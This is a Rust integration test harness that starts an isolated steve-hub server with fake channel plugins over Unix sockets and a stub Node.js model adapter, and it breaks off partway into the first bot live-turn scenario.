//! Isolated end-to-end integration harness: REAL `steve-hub` server (SQLite + all migrations,
//! real `Bus` + `WorkEvent::Item` + `WorkEvent::Decision` + `WorkLiveEvent`, real Axum HTTP API
//! on an ephemeral loopback port != 8440, real supervised `channels.proactive_outbox` and
//! `channels.v2_turn_router` workers, real `steve-core` + in-memory `LocalNode` + fixture ACP
//! adapter, real Prometheus metrics recorder) talking over REAL Unix Domain Sockets
//! (`steve-channel-wire` NDJSON JSON-RPC 2.0 + `SMV2`) to two fake `channel.v2` plugins
//! (`FullBot` and `DelegatedUser`).
//!
//! Strict isolation guarantees:
//! - Fresh `tempfile::TempDir` for `HOME` and `STEVE_HOME` (never touches `~/.steve*`).
//! - Ephemeral loopback `127.0.0.1:0` with explicit `assert_ne!(port, 8440)`.
//! - `steve_modules::net::forbid_in_this_process()` and `STEVE_FORBID_REAL_HOSTS=1`.
//!
//! Run directly or via `hub-rs/crates/steve-hub/tests/e2e-channel-v2.sh`.

#![cfg(unix)]

#[path = "support/local_node.rs"]
mod local_node;

use std::collections::HashMap;
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use serde_json::{Value, json};
use steve_channel_api::{
    AccountMode, AckBatchReq, ActorOrigin, ApprovalDecisionKind, ApprovalOutcome,
    CapabilityGapReason, CapabilityState, ChannelDriver, ChannelError, ChannelErrorCode,
    ContentBlock, DEFAULT_LIVE_TURN_MAX_ANSWER_CHARS, EmojiRef, ErrorScope, EventId,
    ExternalBoundary, HumanInputOutcome, IdempotencyKey, InboundEnvelope, InboundEvent, InlineNode,
    InteractionAction, InteractionEvent, InteractionId, MentionTarget, MessageContent,
    MessageLocator, NoticeCode, OutboundTarget, PrincipalId, PrincipalRef, ProactiveNotifyKind,
    PromptRequestId, ReactionChangedEvent, ReactionOp, RemoteSpaceId, RetryDirective,
    SemanticReaction, SpaceKind, SpaceMetadata, SubscribeReq, SystemNoticeEvent, SystemNoticeKind,
    ThreadId, ThreadTarget, TimestampMs, ToolCategory, TurnEvent, TurnFooter, TurnId,
    TurnTerminalStatus, TurnUsage,
};
use steve_channel_wire::{UnixChannelServer, WireChannelDriver, WireTiming};
use steve_channels::conversations::conv_space;
use steve_channels::fake::channel::FakeChannel;
use steve_channels::fake::v2::{
    CapabilityProfile, DEFAULT_DIRECT_SPACE, DEFAULT_GROUP_SPACE, DEFAULT_OWNER_ID,
    DEFAULT_PEER_ID, FakeChannelDriver,
};
use steve_channels::inbound_v2::{self, InboundV2Outcome};
use steve_channels::live_turn::{
    BotPlacementPolicy, CloseBotTurnParams, HandledInteraction, OpenBotTurnParams,
    SendApprovalParams,
};
use steve_channels::thread_append::{
    AI_MARK_PREFIX, ConversationLanguage, TerminalSummarySections, ThreadAppendNode,
    ThreadAppendOutcome, ThreadAppendPolicy, ThreadAppendStartParams,
};
use steve_hub::api::AppState;
use steve_hub::bus::Bus;
use steve_hub::config::Config;
use steve_hub::plugins::run::Status as PluginStatus;
use steve_hub::wire::core::CoreDomain;
use steve_modules::accounts::repo::NewAccount;
use steve_runtime::testkit::eventually_sync;
use steve_store::channel_message_repo::dialogue;
use steve_store::channel_message_repo::ingress::{self, NewInbound};
use steve_store::channel_message_repo::v2::load_v2_by_ids;
use steve_store::channel_proactive_outbox::{self as outbox_repo, ProactiveOutboxStatus};
use steve_store::channel_spaces;
use steve_store::channel_spaces::preferences::{self as space_prefs, Preference};
use steve_store::channel_task_bindings::{
    self as bindings_repo, BindTaskChannel, TaskReportingMode, TaskStage,
};
use steve_store::testkit::hub::outbox_checks;
use steve_store::{DecisionRows, ItemPatch, NewDecision, NewItem, PlanStep, Store, StoreError};
use steve_types::{
    DecisionStatus, ItemPhase, LiveEvent, MessageId, ThreadPlanEntry, ThreadPlanStatus,
    ThreadProgressKind, WorkLiveEvent, WorkspaceId,
};

const ADAPTER_MODELS: [&str; 2] = ["fixture-smart", "fixture-fast"];

/// Deterministic fixture ACP adapter driving real `steve-core` routing, channel composer
/// (`steve_channels::compose::H_SAFETY`), and B1 disclosure (`steve_channels::disclosure::CHECK_HEAD`)
/// without external model APIs.
fn fake_channel_acp_adapter(dir: &Path) -> PathBuf {
    use std::os::unix::fs::PermissionsExt;
    let p = dir.join("channel-v2-adapter.mjs");
    let body = format!(
        r#"#!/usr/bin/env node
import {{ createInterface }} from "node:readline"

const reply = (head, rest) => {{
  const all = head + "\n" + rest
  if (all.includes("You are the router")) {{
    const line = all.split("\n").findLast(l => l.startsWith("User message: "))
    const text = line ? JSON.parse(line.slice("User message: ".length)) : ""
    if (text.includes("创建事项")) {{
      return JSON.stringify({{
        kind: "item",
        confidence: 0.95,
        signals: ["change"],
        title: "修复 CI 失败",
        goal: "排查构建脚本回归并提交修复",
        bot: "steve",
        project: null,
        explicit_no_project: true
      }})
    }}
    return JSON.stringify({{ kind: "answer", confidence: 0.95, signals: ["question"] }})
  }}
  if (all.includes("【披露检查】")) {{
    return JSON.stringify({{ verdict: "pass", spans: [] }})
  }}
  if (all.includes("【安全规则】")) {{
    return JSON.stringify({{
      outcome: "reply",
      text: "已排查完成：构建参数已校验正常。",
      needs_approval: false,
      why: "直接回复"
    }})
  }}
  return JSON.stringify({{ thought: "", answer: "已排查完成：构建参数已校验正常。", offers: [] }})
}}

const models = {models}
if (process.argv[2] === "--version") {{ console.log("9.9.9 (stub)"); process.exit(0) }}
const send = (o) => process.stdout.write(JSON.stringify({{ jsonrpc: "2.0", ...o }}) + "\n")
const state = {{ system: "", model: models[0] ?? "default", effort: "medium", mode: "default" }}
const modelOptions = models.map((value) => ({{ value }}))
const options = () => [
  {{ id: "model", category: "model", type: "select", currentValue: state.model, options: modelOptions }},
  {{ id: "effort", category: "thought_level", type: "select", currentValue: state.effort,
    options: ["low", "medium", "high", "xhigh", "max"].map((value) => ({{ value }})) }},
]
createInterface({{ input: process.stdin }}).on("line", (line) => {{
  const msg = JSON.parse(line)
  const p = msg.params ?? {{}}
  let result = {{}}
  if (msg.method === "initialize") {{
    result = {{ protocolVersion: 1, agentCapabilities: {{ promptCapabilities: {{ image: true }},
      sessionCapabilities: {{ systemPrompt: {{ mode: {{ override: {{}}, append: {{}} }} }} }} }} }}
  }} else if (msg.method === "session/new") {{
    state.system = (p.systemPrompt?.content ?? []).map((b) => b.text).join("\n\n")
    result = {{ sessionId: "s1", modes: {{ currentModeId: state.mode, availableModes: [{{ id: "default" }}, {{ id: "plan" }}, {{ id: "bypassPermissions" }}] }}, configOptions: options() }}
  }} else if (msg.method === "session/set_mode") {{
    state.mode = p.modeId ?? state.mode
    result = {{}}
  }} else if (msg.method === "session/set_config_option") {{
    state[p.configId] = p.value
    result = {{ configOptions: options() }}
  }} else if (msg.method === "session/prompt") {{
    const text = (p.prompt ?? []).filter((b) => b.type === "text").map((b) => b.text).join("\n\n")
    const out = reply(state.system, text)
    send({{ method: "session/update", params: {{ sessionId: p.sessionId, update: {{ sessionUpdate: "agent_message_chunk", content: {{ type: "text", text: out }} }} }} }})
    result = {{ stopReason: "end_turn" }}
  }}
  if (msg.id !== undefined) send({{ id: msg.id, result }})
}})
"#,
        models = json!(ADAPTER_MODELS)
    );
    std::fs::write(&p, body).expect("write fixture ACP adapter");
    std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).expect("chmod adapter");
    p
}

struct IsolatedHubEnv {
    _home: tempfile::TempDir,
    _local_node: Option<local_node::AttachedLocalNode>,
    _bot_server: UnixChannelServer,
    _delegated_server: UnixChannelServer,
    base: String,
    port: u16,
    http: reqwest::Client,
    cookie: String,
    ws: String,
    bot_id: String,
    owner_user_id: String,
    store: Store,
    bus: Bus,
    domain: Arc<CoreDomain>,
    modules: steve_modules::Modules,
    channels: steve_channels::Channels,
    bot_conn_id: String,
    delegated_conn_id: String,
    bot_fake: Arc<FakeChannelDriver>,
    delegated_fake: Arc<FakeChannelDriver>,
    bot_wire: Arc<WireChannelDriver>,
    _delegated_wire: Arc<WireChannelDriver>,
}

impl IsolatedHubEnv {
    async fn start() -> Self {
        Self::start_inner(false).await
    }

    async fn start_with_local_node() -> Self {
        Self::start_inner(true).await
    }

    async fn start_inner(with_local_node: bool) -> Self {
        steve_modules::net::forbid_in_this_process();
        steve_hub::metrics::install();

        let home = tempfile::tempdir().expect("isolated temp STEVE_HOME");
        let root = home.path().to_path_buf();
        let steve_home = root.join("steve");
        let run_dir = steve_home.join("run");
        std::fs::create_dir_all(&run_dir).expect("create run dir");

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .expect("bind ephemeral loopback port");
        let port = listener.local_addr().expect("local addr").port();
        assert_ne!(
            port, 8440,
            "isolated E2E harness must never touch port 8440"
        );

        let adapter_path = if with_local_node {
            fake_channel_acp_adapter(&root).display().to_string()
        } else {
            "/usr/bin/false".to_owned()
        };

        let mut vars: HashMap<String, String> = HashMap::new();
        for (k, v) in [
            ("HOME", root.display().to_string()),
            ("STEVE_HOME", steve_home.display().to_string()),
            ("STEVE_PORT", port.to_string()),
            ("STEVE_HOST", "127.0.0.1".into()),
            ("STEVE_PUBLIC_URL", format!("http://127.0.0.1:{port}")),
            ("STEVE_DEV_LOGIN", "1".into()),
            ("STEVE_REPO", "/nonexistent".into()),
            ("STEVE_VAULT_KEYSTORE", "file".into()),
            ("STEVE_FORBID_REAL_HOSTS", "1".into()),
            (
                "STEVE_NO_RESUME",
                if with_local_node { "0" } else { "1" }.into(),
            ),
            ("STEVE_LOCAL_NODE_PORT", "0".into()),
            ("STEVE_BACKUP", "off".into()),
            ("CLAUDE_CODE_EXECUTABLE", "/usr/bin/false".into()),
            ("CODEX_EXECUTABLE", "/usr/bin/false".into()),
            ("STEVE_ADAPTER_CLAUDE", adapter_path.clone()),
            ("STEVE_ADAPTER_CODEX", adapter_path),
            ("STEVE_ADAPTER_PI", "/usr/bin/false".into()),
            ("STEVE_WEB_DIR", root.join("no-web").display().to_string()),
        ] {
            vars.insert(k.into(), v);
        }
        if with_local_node {
            vars.insert("STEVE_MODELS_SMART".into(), ADAPTER_MODELS[0].into());
            vars.insert("STEVE_MODELS_FAST".into(), ADAPTER_MODELS[1].into());
        }
        let vars = Arc::new(vars);
        let get = {
            let vars = vars.clone();
            move |k: &str| vars.get(k).cloned()
        };

        let cfg = Arc::new(Config::from_vars(&get).expect("Hub config"));
        for d in [&cfg.data_dir, &cfg.worktrees, &cfg.scratch] {
            std::fs::create_dir_all(d).expect("create Hub data dirs");
        }
        let db_path = cfg.data_dir.join("steve.sqlite3");
        let bus = Bus::new(Arc::new(steve_runtime::cache::Caches::new(
            Default::default(),
        )));
        struct E2eFakeExtension(Arc<FakeChannel>);
        impl steve_hub::extension::Extension for E2eFakeExtension {
            fn id(&self) -> &str {
                "e2e.fake"
            }
            fn declare(
                &self,
                d: &mut steve_hub::extension::Declare<'_>,
            ) -> Result<(), steve_hub::extension::ExtensionError> {
                use steve_channels::ChannelAdapter;
                use steve_channels::ext::{ChannelDecl, ChannelSide};
                d.channel(
                    ChannelSide::new(
                        ChannelDecl::new(FakeChannel::ID)
                            .handle_system(FakeChannel::SYSTEM)
                            .features(self.0.features()),
                        self.0.clone(),
                    )
                    .adapter(self.0.clone()),
                )
            }
        }
        let assembly =
            steve_hub::Assembly::builtin().with(E2eFakeExtension(Arc::new(FakeChannel::new())));
        let wired = steve_hub::wire::wire_assembly(&cfg, &bus, Arc::new(get), &assembly)
            .expect("wire real Hub assembly");

        let attached_local_node = if with_local_node {
            let attached = local_node::attach(&wired, &cfg, &vars).await;
            wired
                .domain
                .harnesses(true)
                .await
                .expect("probe fixture model catalogue");
            attached
        } else {
            None
        };

        let channels = wired.seams.channels.clone();
        let modules = wired.modules.clone().expect("modules installed");
        let store = modules.store.clone();
        let domain = wired.domain.clone();
        let bus_handle = bus.clone();
        let st = AppState::new(cfg.clone(), wired.backend, wired.domain, bus)
            .with_modules(wired.modules)
            .with_node(wired.node);

        steve_hub::app::boot(&st).await.expect("boot Hub");
        if with_local_node {
            local_node::start_jobs(wired.jobs, &st.jobs);
        } else {
            for job in wired.jobs {
                job.start(&st.jobs);
            }
        }

        let app = steve_hub::app::app(
            st,
            wired.auth,
            wired.mcp,
            wired.module_routes,
            wired.root_routes,
        );
        tokio::spawn(async move {
            let _ = axum::serve(
                listener,
                app.into_make_service_with_connect_info::<SocketAddr>(),
            )
            .await;
        });

        let base = format!("http://127.0.0.1:{port}");
        let http = reqwest::Client::builder()
            .no_proxy()
            .redirect(reqwest::redirect::Policy::none())
            .build()
            .expect("reqwest client");

        // Verify live HTTP healthz + dev login + shell workspace/bot discovery.
        let health = http
            .get(format!("{base}/healthz"))
            .send()
            .await
            .expect("GET /healthz");
        let health_status = health.status().as_u16();
        let health_body = health.text().await.unwrap_or_default();
        assert_eq!(health_status, 200, "GET /healthz failed: {health_body}");

        let login = http
            .get(format!("{base}/auth/dev"))
            .send()
            .await
            .expect("GET /auth/dev");
        let cookie = login
            .headers()
            .get_all("set-cookie")
            .iter()
            .filter_map(|v| v.to_str().ok())
            .find(|c| c.starts_with("steve_session="))
            .map(|c| c.split(';').next().unwrap_or_default().to_owned())
            .expect("dev session cookie");

        let shell_resp = http
            .get(format!("{base}/api/shell"))
            .header("cookie", &cookie)
            .send()
            .await
            .expect("GET /api/shell");
        assert_eq!(shell_resp.status().as_u16(), 200);
        let shell: Value = shell_resp.json().await.expect("shell JSON");
        let bot_id = shell["bots"][0]["id"]
            .as_str()
            .expect("default bot id")
            .to_owned();
        let ws = "default".to_owned();
        let owner_user_id =
            outbox_checks::users_id_by_subject(&db_path, "dev:local").expect("dev:local user id");
        let who = steve_modules::Caller {
            ws: ws.clone(),
            me: owner_user_id.clone(),
        };

        // Seed two independent Hub connections (Bot + DelegatedUser).
        let (bot_conn_id, _) = FakeChannel::seed_bot_connection(
            &store,
            &who,
            "fake_bot_e2e_handle",
            "Isolated E2E Bot",
        )
        .expect("seed bot connection");
        let (delegated_conn_id, _) =
            FakeChannel::seed_connection(&store, &who, Some("u_owner_personal_e2e"))
                .expect("seed delegated connection");

        // Link `DEFAULT_OWNER_ID` ("u_owner_1") to the Hub owner's `me` party so real
        // `inbound_v2::handle_envelope` resolves IM owner identity for item creation and
        // bidirectional IM -> Hub decision settlement.
        store
            .write(|w| {
                let me = w
                    .contacts()
                    .me(&ws, &owner_user_id)?
                    .expect("owner me party");
                steve_store::Accounts(w).insert(
                    &ws,
                    &NewAccount {
                        system_id: FakeChannel::SYSTEM.into(),
                        family: "slack_user".into(),
                        party_id: me.id,
                        kind: "personal".into(),
                        handle: DEFAULT_OWNER_ID.into(),
                        handle_display: DEFAULT_OWNER_ID.into(),
                        display_name: "Owner".into(),
                        verified: true,
                        confidence: 1.0,
                        source: "connect".into(),
                        source_label: String::new(),
                    },
                )?;
                Ok::<_, StoreError>(())
            })
            .expect("link DEFAULT_OWNER_ID to owner me party");

        // Start two real Unix Domain Socket channel.v2 plugin servers inside isolated STEVE_HOME/run.
        let bot_fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
        let delegated_fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));

        let bot_sock: PathBuf = run_dir.join("bot-plugin.sock");
        let delegated_sock: PathBuf = run_dir.join("delegated-plugin.sock");
        let bot_server =
            UnixChannelServer::bind(&bot_sock, bot_fake.clone()).expect("bind bot UDS");
        let delegated_server = UnixChannelServer::bind(&delegated_sock, delegated_fake.clone())
            .expect("bind delegated UDS");

        // Connect Hub's real WireChannelDriver over Unix sockets and register in DriverRegistry.
        let bot_wire = Arc::new(
            WireChannelDriver::connect_unix_labeled(
                &bot_sock,
                "fake_bot_e2e",
                WireTiming::default(),
            )
            .await
            .expect("connect bot wire over UDS"),
        );
        let bot_hello = bot_wire.hello().await.expect("bot hello over UDS");
        assert_eq!(bot_hello.account_mode, AccountMode::Bot);
        assert!(matches!(
            bot_hello.capabilities.live_turn,
            CapabilityState::Available { .. }
        ));
        channels
            .drivers()
            .register(&bot_conn_id, bot_wire.clone(), bot_hello);

        let delegated_wire = Arc::new(
            WireChannelDriver::connect_unix_labeled(
                &delegated_sock,
                "fake_delegated_e2e",
                WireTiming::default(),
            )
            .await
            .expect("connect delegated wire over UDS"),
        );
        let delegated_hello = delegated_wire
            .hello()
            .await
            .expect("delegated hello over UDS");
        assert_eq!(delegated_hello.account_mode, AccountMode::DelegatedUser);
        assert_eq!(
            delegated_hello.capabilities.live_turn,
            CapabilityState::Unavailable {
                reason: CapabilityGapReason::ModeUnsupported
            }
        );
        channels
            .drivers()
            .register(&delegated_conn_id, delegated_wire.clone(), delegated_hello);

        eprintln!(
            "[e2e] isolated Hub running on {base} (STEVE_HOME={}, bot_sock={}, delegated_sock={}, local_node={with_local_node})",
            steve_home.display(),
            bot_sock.display(),
            delegated_sock.display(),
        );

        Self {
            _home: home,
            _local_node: attached_local_node,
            _bot_server: bot_server,
            _delegated_server: delegated_server,
            base,
            port,
            http,
            cookie,
            ws,
            bot_id,
            owner_user_id,
            store,
            bus: bus_handle,
            domain,
            modules,
            channels,
            bot_conn_id,
            delegated_conn_id,
            bot_fake,
            delegated_fake,
            bot_wire,
            _delegated_wire: delegated_wire,
        }
    }

    async fn call(&self, method: &str, path: &str, body: Option<Value>) -> (u16, Value) {
        let m = reqwest::Method::from_bytes(method.as_bytes()).expect("HTTP method");
        let mut req = self
            .http
            .request(m, format!("{}{path}", self.base))
            .header("cookie", &self.cookie);
        if let Some(b) = body {
            req = req.json(&b);
        }
        let resp = req.send().await.expect("HTTP request to isolated Hub");
        let status = resp.status().as_u16();
        let text = resp.text().await.unwrap_or_default();
        (
            status,
            serde_json::from_str(&text).unwrap_or(Value::String(text)),
        )
    }

    /// Creates an active Hub work item so real `POST /api/items/{id}/lifecycle` can transition it.
    fn create_active_item(&self, title: &str, goal: &str) -> String {
        let item = self
            .store
            .items()
            .create(
                &self.ws,
                &NewItem {
                    title: title.to_owned(),
                    goal: goal.to_owned(),
                    bot_id: self.bot_id.clone(),
                    project_id: None,
                    kind: None,
                    phase: Some(ItemPhase::Active),
                    source: None,
                    parent: None,
                    tags: vec![],
                    requested_by: None,
                    title_fallback: false,
                    origin: steve_types::ItemOrigin::Requested {
                        by: steve_types::RequestedBy::Member {
                            id: self.owner_user_id.clone(),
                        },
                    },
                },
            )
            .expect("store create item")
            .expect("item created");
        item.id
    }

    /// Records the agent's delivery summary (`decisions.kind = "accept"`) and transitions the real
    /// Hub work item to `closed/done` via `POST /api/items/{id}/lifecycle`, emitting a real
    /// `WorkEvent::Item` on Hub's `Bus` to wake `channels.proactive_outbox`.
    async fn finish_item_via_http(&self, item_id: &str, delivery_summary: &str) {
        self.store
            .decisions()
            .create(&NewDecision {
                workspace_id: self.ws.clone(),
                kind: "accept".to_owned(),
                subject_type: "item".to_owned(),
                subject_id: item_id.to_owned(),
                item_id: Some(item_id.to_owned()),
                session_id: None,
                question: "交付验收".to_owned(),
                question_template: None,
                draft: Some(delivery_summary.to_owned()),
                options: None,
                requested_by: self.bot_id.clone(),
                source: None,
                wait: None,
                card: None,
            })
            .expect("record delivery summary decision");

        let (st_get, detail) = self
            .call("GET", &format!("/api/items/{item_id}"), None)
            .await;
        assert_eq!(st_get, 200, "GET item detail failed: {detail}");
        let cycle = detail["lifecycle"]["cycle"].as_i64().unwrap_or(1);
        let revision = detail["lifecycle"]["revision"].as_i64().unwrap_or(0);
        let (st_fin, body) = self
            .call(
                "POST",
                &format!("/api/items/{item_id}/lifecycle"),
                Some(json!({
                    "command": "finish",
                    "expected_cycle": cycle,
                    "expected_revision": revision,
                })),
            )
            .await;
        assert_eq!(st_fin, 200, "POST /lifecycle finish failed: {body}");
        assert_eq!(body["item"]["phase"], "closed", "{body}");
    }

    /// Seeds a Hub space row for a connection and returns its `space_id`.
    fn seed_space(
        &self,
        conn_id: &str,
        remote_space_id: &str,
        space_name: &str,
        ai_mark: Option<bool>,
        now_ms: i64,
    ) -> String {
        self.store
            .write(|w| {
                if !channel_spaces::rows::by_chat(w, &self.ws, remote_space_id)?
                    .iter()
                    .any(|s| s.connection_id == conn_id)
                {
                    channel_spaces::registration::create(
                        w,
                        &channel_spaces::registration::Space {
                            ws: &self.ws,
                            system: FakeChannel::SYSTEM,
                            connection: conn_id,
                            kind: "group",
                            external: remote_space_id,
                            name: space_name,
                            member_count: 4,
                            bot_count: Some(1),
                            membership_verified_conn: None,
                            has_external: false,
                            disclosure: "internal",
                            participation_mode: steve_types::ParticipationMode::Active,
                            platform: Some("example"),
                            now: now_ms,
                        },
                    )?;
                }
                let space_id = channel_spaces::rows::by_chat(w, &self.ws, remote_space_id)?
                    .into_iter()
                    .find(|s| s.connection_id == conn_id)
                    .expect("seeded space")
                    .id;
                if let Some(mark) = ai_mark {
                    space_prefs::set(
                        w,
                        &self.ws,
                        &space_id,
                        Preference::AiMark(Some(mark)),
                        now_ms,
                    )?;
                }
                Ok::<_, StoreError>(space_id)
            })
            .expect("seed space")
    }

    /// Configures a space with a catch-all `reply` rule so real inbound messages reach `converse`.
    fn configure_space_reply_rule(&self, space_id: &str, now_ms: i64) {
        let rules = json!([{"when": {"kind": "all"}, "act": "reply"}]);
        let defaults = json!({});
        self.store
            .write(|w| {
                let disclosure = space_prefs::settings(w, space_id)?
                    .map(|s| s.disclosure)
                    .unwrap_or_else(|| "internal".to_owned());
                space_prefs::configure(
                    w,
                    space_id,
                    &space_prefs::Settings {
                        duty: "",
                        rules: Some(&rules),
                        participation_mode: steve_types::ParticipationMode::Active,
                        item_intake: None,
                        item_intake_set_by: None,
                        collab: false,
                        memory_scope: "space",
                        disclosure: &disclosure,
                        item_defaults: &defaults,
                        revision: 1,
                    },
                    now_ms,
                )
            })
            .expect("configure space reply rule");
    }

    /// Seeds a verified owner-only private DM space (`Disclosure = private`, `InternalOnly`,
    /// `members_complete = true`) so Bot `LiveTurn` streaming satisfies R2-B2.
    fn seed_private_owner_dm_space(
        &self,
        conn_id: &str,
        remote_space_id: &str,
        space_name: &str,
        ai_mark: Option<bool>,
        now_ms: i64,
    ) -> String {
        self.store
            .write(|w| {
                let me = w
                    .contacts()
                    .me(&self.ws, &self.owner_user_id)?
                    .expect("owner me party");
                let realm_handle = format!("fake-realm-1:id:{DEFAULT_OWNER_ID}");
                let owner_acc_id = match steve_store::Accounts(w).by_handle(
                    &self.ws,
                    FakeChannel::SYSTEM,
                    &realm_handle,
                )? {
                    Some(id) => id,
                    None => {
                        steve_store::Accounts(w)
                            .insert(
                                &self.ws,
                                &NewAccount {
                                    system_id: FakeChannel::SYSTEM.into(),
                                    family: "slack_user".into(),
                                    party_id: me.id,
                                    kind: "personal".into(),
                                    handle: realm_handle,
                                    handle_display: DEFAULT_OWNER_ID.into(),
                                    display_name: "Owner".into(),
                                    verified: true,
                                    confidence: 1.0,
                                    source: "connect".into(),
                                    source_label: String::new(),
                                },
                            )?
                            .id
                    }
                };

                if !channel_spaces::rows::by_chat(w, &self.ws, remote_space_id)?
                    .iter()
                    .any(|s| s.connection_id == conn_id)
                {
                    channel_spaces::registration::create(
                        w,
                        &channel_spaces::registration::Space {
                            ws: &self.ws,
                            system: FakeChannel::SYSTEM,
                            connection: conn_id,
                            kind: "dm",
                            external: remote_space_id,
                            name: space_name,
                            member_count: 1,
                            bot_count: Some(1),
                            membership_verified_conn: Some(conn_id),
                            has_external: false,
                            disclosure: "private",
                            participation_mode: steve_types::ParticipationMode::Active,
                            platform: Some("example"),
                            now: now_ms,
                        },
                    )?;
                }
                let space_id = channel_spaces::rows::by_chat(w, &self.ws, remote_space_id)?
                    .into_iter()
                    .find(|s| s.connection_id == conn_id)
                    .expect("seeded private DM space")
                    .id;
                channel_spaces::members::add(
                    w,
                    &self.ws,
                    &space_id,
                    &owner_acc_id,
                    "member",
                    now_ms,
                )?;
                channel_spaces::v2::update_meta(
                    w,
                    &self.ws,
                    &space_id,
                    &channel_spaces::v2::SpaceV2MetaUpdate {
                        avatar_asset_id: None,
                        native_url: None,
                        external_boundary: ExternalBoundary::InternalOnly,
                        members_complete: true,
                        member_count: Some(1),
                        human_member_count: Some(1),
                        bot_member_count: Some(1),
                        verified_conn: Some(conn_id),
                    },
                    steve_types::SpaceEventKind::Data,
                    now_ms,
                )?;
                if let Some(mark) = ai_mark {
                    space_prefs::set(
                        w,
                        &self.ws,
                        &space_id,
                        Preference::AiMark(Some(mark)),
                        now_ms,
                    )?;
                }
                Ok::<_, StoreError>(space_id)
            })
            .expect("seed private owner DM space")
    }

    /// Seeds a verified private owner DM space + inbound trigger message.
    #[allow(clippy::too_many_arguments)]
    fn seed_private_owner_dm_space_and_trigger(
        &self,
        conn_id: &str,
        remote_space_id: &str,
        space_name: &str,
        trigger_ext_id: &str,
        trigger_text: &str,
        ai_mark: Option<bool>,
        now_ms: i64,
    ) -> (String, String) {
        let space_id =
            self.seed_private_owner_dm_space(conn_id, remote_space_id, space_name, ai_mark, now_ms);
        let cm_id = self
            .store
            .write(|w| {
                let empty = json!([]);
                let cm_id = ingress::insert(
                    w,
                    &NewInbound {
                        ws: &self.ws,
                        space_id: &space_id,
                        external_id: trigger_ext_id,
                        thread_key: None,
                        reply_to: None,
                        root_id: None,
                        sender_account_id: None,
                        sender_party_id: None,
                        text: trigger_text,
                        attachments: &empty,
                        mentions: &empty,
                        created: now_ms,
                        content_key: None,
                        fallback_from: None,
                        history: None,
                        seen_by: 1,
                    },
                )?
                .expect("insert trigger message");
                Ok::<_, StoreError>(cm_id)
            })
            .expect("seed trigger");
        (space_id, cm_id)
    }

    /// Seeds a Hub space + inbound trigger message for a given connection and remote space id.
    #[allow(clippy::too_many_arguments)]
    fn seed_space_and_trigger(
        &self,
        conn_id: &str,
        remote_space_id: &str,
        space_name: &str,
        trigger_ext_id: &str,
        trigger_text: &str,
        ai_mark: Option<bool>,
        now_ms: i64,
    ) -> (String, String) {
        let space_id = self.seed_space(conn_id, remote_space_id, space_name, ai_mark, now_ms);
        let cm_id = self
            .store
            .write(|w| {
                let empty = json!([]);
                let cm_id = ingress::insert(
                    w,
                    &NewInbound {
                        ws: &self.ws,
                        space_id: &space_id,
                        external_id: trigger_ext_id,
                        thread_key: None,
                        reply_to: None,
                        root_id: None,
                        sender_account_id: None,
                        sender_party_id: None,
                        text: trigger_text,
                        attachments: &empty,
                        mentions: &empty,
                        created: now_ms,
                        content_key: None,
                        fallback_from: None,
                        history: None,
                        seen_by: 1,
                    },
                )?
                .expect("insert trigger message");
                Ok::<_, StoreError>(cm_id)
            })
            .expect("seed trigger");
        (space_id, cm_id)
    }
}

async fn recv_uds_envelope(
    rx: &mut tokio::sync::mpsc::Receiver<steve_channel_api::InboundBatch>,
    wire: &WireChannelDriver,
    sub_id: &steve_channel_api::SubscriptionId,
    predicate: impl Fn(&InboundEvent) -> bool,
) -> InboundEnvelope {
    let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
    loop {
        let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
        assert!(
            !remaining.is_zero(),
            "timed out waiting for matching UDS InboundEnvelope"
        );
        let batch = tokio::time::timeout(remaining, rx.recv())
            .await
            .expect("UDS inbound batch timeout")
            .expect("UDS batch channel open");
        let seq = batch.seq;
        wire.ack(AckBatchReq {
            subscription: sub_id.clone(),
            seq,
        })
        .await
        .expect("ack UDS batch");
        if let Some(env) = batch.events.into_iter().find(|e| predicate(&e.payload)) {
            return env;
        }
    }
}

/// Scenario 1: Real isolated Hub + real `steve-core` + in-memory `LocalNode` + Bot UDS wire plugin
/// driven 100% through production wiring (Runtime B2):
/// - 1A (Inline Bot live turn): UDS `changes.batch` `MessageCreated` -> REAL `inbound_v2::handle_envelope`
///   -> REAL `Channels::converse` (`maybe_open_bot_live_turn`, `MainTimeline + reply_to`, ZERO reactions)
///   -> REAL `steve-core` + `conv_reply` (`H_SAFETY`) + `conv_deliver` + B1 Disclosure (`CHECK_HEAD`)
///   -> auto-closes Bot live turn over UDS (`turns.close(Completed)`), persists `chan_messages` + `reply_basis`;
/// - 1B (Escalated Item + real `Bus` `WorkLiveEvent` + real HTTP `finish`): UDS `MessageCreated`
///   -> REAL `inbound_v2` -> REAL `steve-core` creates Hub `Item` -> REAL `conv_deliver` binds
///   `task_channel_bindings` (`LiveTurn` + `active_turn_id`) and keeps live card OPEN
///   -> REAL `Bus::live(WorkLiveEvent::{SteveProgress, SteveTool, SteveDraft})` with `chan:<space_id>`
///   -> REAL supervised `channels.v2_turn_router` forwards over UDS `turns.event` (monotonic `seq`,
///   `ToolCategory::Shell`) -> REAL HTTP `POST /api/items/{id}/lifecycle` (`finish`)
///   -> REAL supervised `channels.proactive_outbox` auto-closes Bot live turn over UDS;
/// - 1C: Long answer (> 6000 chars) continuation + card-open failure fallback (`Ack` replaced by `Done`,
///   final trigger reaction count == 1) + real Prometheus metrics verified.
#[tokio::test(flavor = "multi_thread")]
async fn e2e_bot_live_turn_real_inbound_bus_conv_deliver_http_finish_and_fallback_over_uds() {
    let e = IsolatedHubEnv::start_with_local_node().await;
    assert_ne!(e.port, 8440);
    let now = e.channels.now();

    let space_id = e.seed_private_owner_dm_space(
        &e.bot_conn_id,
        DEFAULT_DIRECT_SPACE,
        "E2E Bot Private DM",
        None,
        now,
    );
    // Real v2 membership verification -> keeps `InternalOnly` + `members_complete = true`
    // and strictly owner-only audience so `Channels::converse` enables Bot live streaming (R2-B2).
    e.channels
        .sync_space_members_v2(&e.ws, &e.bot_conn_id, DEFAULT_DIRECT_SPACE)
        .await
        .expect("sync_space_members_v2");
    e.configure_space_reply_rule(&space_id, now);

    let bound = e
        .channels
        .drivers()
        .get(&e.bot_conn_id)
        .expect("registered bot wire driver");

    // Subscribe to real UDS `changes.batch` stream so inbound messages cross the wire first.
